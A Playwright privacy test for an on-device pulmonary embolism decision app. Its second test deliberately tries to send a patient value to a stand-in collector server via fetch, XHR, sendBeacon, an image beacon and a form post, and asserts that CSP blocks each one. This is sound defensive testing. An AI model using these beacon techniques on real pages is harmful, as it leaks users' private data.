// Privacy regression test: proves the app keeps patient inputs on the device.
//
// 1. Drives both pathways end to end (plus Copy Summary) while recording every
//    request the page makes. Anything other than the page itself is a failure.
// 2. Deliberately tries to send data out (fetch, XHR, sendBeacon, an image
//    beacon, a form post) to a real local server, and checks that the
//    Content-Security-Policy blocks every attempt: the server must receive
//    nothing. (Chromium can emit a 'request' event for a CSP-blocked attempt,
//    so a real listener is the only proof nothing left the page.)
// 3. Checks that nothing is left in cookies or browser storage, that the
//    embedded fonts load, that numeric fields opt out of autofill, and that
//    the About screen carries the privacy statement.
//
// Run with: node tests/test_privacy.js   (requires `playwright`)

const { chromium } = require('playwright');
const path = require('path');
const http = require('http');

function assert(cond, msg) {
  if (!cond) throw new Error('ASSERTION FAILED: ' + msg);
  console.log('  ok - ' + msg);
}

(async () => {
  // A real server standing in for an outside collector.
  const hits = [];
  const server = http.createServer((req, res) => { hits.push(req.method + ' ' + req.url); res.end('ok'); });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const collector = 'http://127.0.0.1:' + server.address().port;

  const browser = await chromium.launch();
  const context = await browser.newContext();
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  const page = await context.newPage();
  const url = 'file://' + path.resolve(__dirname, '..', 'index.html');

  // Every request that reaches the network layer, other than the page itself.
  const outbound = [];
  page.on('request', (req) => {
    const u = req.url();
    if (u !== url && !u.startsWith('data:')) outbound.push(u);
  });
  const pageErrors = [];
  page.on('pageerror', (e) => pageErrors.push(e.message));

  async function home() {
    await page.goto(url);
    await page.waitForSelector('#scr-home.active');
  }

  // ---------- Test 1: full use of both pathways makes no outbound request ----------
  console.log('\nTest 1: both pathways, end to end, make no outbound request');
  await home();
  // Clinical Gestalt: Low -> PERC positive -> D-dimer -> result -> copy summary
  await page.click('[data-go="gw-gestalt"]');
  await page.click('.tier-card.tier-low');
  await page.click('#gw-btn-next-step');
  await page.waitForSelector('#scr-gw-perc.active');
  await page.fill('#f-gw-age', '95');
  await page.click('#gw-perc-fresh-list [data-key="hemoptysis"]');
  await page.click('#gw-btn-perc-continue');
  await page.waitForSelector('#scr-gw-ddimer.active');
  await page.click('#gw-years-list [data-key="hemoptysis"]');
  await page.fill('#f-gw-ddimer', '640');
  await page.click('#gw-btn-interpret');
  await page.waitForSelector('#scr-gw-final.active');
  await page.click('#gw-btn-copy');
  await page.waitForSelector('#gw-toast.show');
  const copied = await page.evaluate(() => navigator.clipboard.readText());
  assert(copied.includes('Clinical Gestalt Pathway Summary'), 'Copy Summary reaches the local clipboard');
  assert(!/\b95\b/.test(copied), 'copied summary does not contain the patient\'s age');

  // Wells Expanded: through to the high-probability result
  await home();
  await page.click('[data-go="resp"]');
  await page.click('#resp-list [data-key="syncope"]');
  await page.click('[data-go="assoc"]');
  await page.fill('#f-sbp', '120');
  await page.fill('#f-hr', '85');
  await page.fill('#f-raSpo2', '97');
  await page.click('#btn-continue-assoc');
  await page.waitForSelector('#scr-judgment.active');
  await page.click('#altdx-list [data-key="lessLikely"]');
  await page.click('#btn-see-results');
  await page.click('#btn-next-step');
  await page.waitForSelector('#scr-final.active');
  await page.click('#btn-copy');
  await page.waitForSelector('#toast.show');
  assert(outbound.length === 0, 'no outbound requests during normal use, got ' + JSON.stringify(outbound));

  // ---------- Test 2: deliberate exfiltration attempts are blocked by the CSP ----------
  console.log('\nTest 2: the Content-Security-Policy blocks every way out');
  await home();
  const attempts = await page.evaluate(async (collector) => {
    const violations = [];
    document.addEventListener('securitypolicyviolation', (e) => violations.push(e.effectiveDirective));
    const target = collector + '/collect?hr=104';
    const out = {};
    try { await fetch(target); out.fetch = 'sent'; } catch (e) { out.fetch = 'blocked'; }
    out.xhr = await new Promise((resolve) => {
      try {
        const x = new XMLHttpRequest();
        x.onload = () => resolve('sent');
        x.onerror = () => resolve('blocked');
        x.open('GET', target);
        x.send();
      } catch (e) { resolve('blocked'); }
    });
    try { navigator.sendBeacon(target, 'hr=104'); } catch (e) { /* counted via violations */ }
    out.image = await new Promise((resolve) => {
      const img = new Image();
      img.onload = () => resolve('sent');
      img.onerror = () => resolve('blocked');
      img.src = target;
    });
    const form = document.createElement('form');
    form.method = 'POST';
    form.action = target;
    document.body.appendChild(form);
    try { form.submit(); } catch (e) { /* counted via violations */ }
    await new Promise((r) => setTimeout(r, 300));
    out.violations = violations;
    return out;
  }, collector);
  assert(attempts.fetch === 'blocked', 'fetch() to an outside server is blocked');
  assert(attempts.xhr === 'blocked', 'XMLHttpRequest to an outside server is blocked');
  assert(attempts.image === 'blocked', 'image beacon to an outside server is blocked');
  assert(attempts.violations.filter((d) => d === 'connect-src').length >= 3,
         'fetch, XHR and sendBeacon each raise a connect-src violation, got ' + JSON.stringify(attempts.violations));
  assert(attempts.violations.includes('form-action'), 'form submission to an outside server is blocked');
  await page.waitForTimeout(300);
  assert(await page.url() === url, 'page did not navigate away via the form');
  await page.waitForTimeout(500);
  assert(hits.length === 0, 'the collector server received nothing, got ' + JSON.stringify(hits));

  // ---------- Test 3: nothing persists, fonts are local, autofill is off ----------
  console.log('\nTest 3: no persistence, local fonts, autofill off, privacy statement');
  const persisted = await page.evaluate(() => {
    let ls = 0, ss = 0;
    try { ls = localStorage.length; } catch (e) { /* storage unavailable counts as empty */ }
    try { ss = sessionStorage.length; } catch (e) { /* same */ }
    return { ls, ss, cookie: document.cookie };
  });
  assert(persisted.ls === 0 && persisted.ss === 0 && persisted.cookie === '',
         'no localStorage, sessionStorage or cookies written, got ' + JSON.stringify(persisted));
  const fonts = await page.evaluate(async () => {
    await document.fonts.ready;
    return {
      manrope: document.fonts.check('800 16px Manrope'),
      plex: document.fonts.check('600 16px "IBM Plex Mono"'),
      externalLinks: document.querySelectorAll('link[href^="http"], script[src]').length,
    };
  });
  assert(fonts.manrope && fonts.plex, 'embedded Manrope and IBM Plex Mono fonts load');
  assert(fonts.externalLinks === 0, 'no external stylesheets or scripts are referenced');
  const autofill = await page.$$eval('input[type="number"]',
    (els) => els.map((e) => e.id + '=' + e.getAttribute('autocomplete')));
  assert(autofill.length > 0 && autofill.every((s) => s.endsWith('=off')),
         'every numeric field opts out of autofill (' + autofill.length + ' fields)');
  await home(); // clear the blocked form post's pending navigation
  await page.click('#scr-home [data-go="privacy"]');
  await page.waitForSelector('#scr-privacy.active');
  assert(await page.isVisible('#privacy-statement'), 'home screen Privacy link opens the privacy statement');
  const privacy = await page.textContent('#privacy-statement');
  assert(privacy.includes('processed only on this device') && privacy.includes('No patient identifiers'),
         'privacy statement says inputs stay on the device and no identifiers are requested');

  await browser.close();
  server.close();
  if (pageErrors.length) {
    pageErrors.forEach((e) => console.log('  PAGE ERROR: ' + e));
    console.log('\nFAILED: page errors present');
    process.exit(1);
  }
  console.log('\nALL TESTS PASSED');
})().catch((e) => {
  console.error('\nTEST FAILURE: ' + e.message);
  process.exit(1);
});
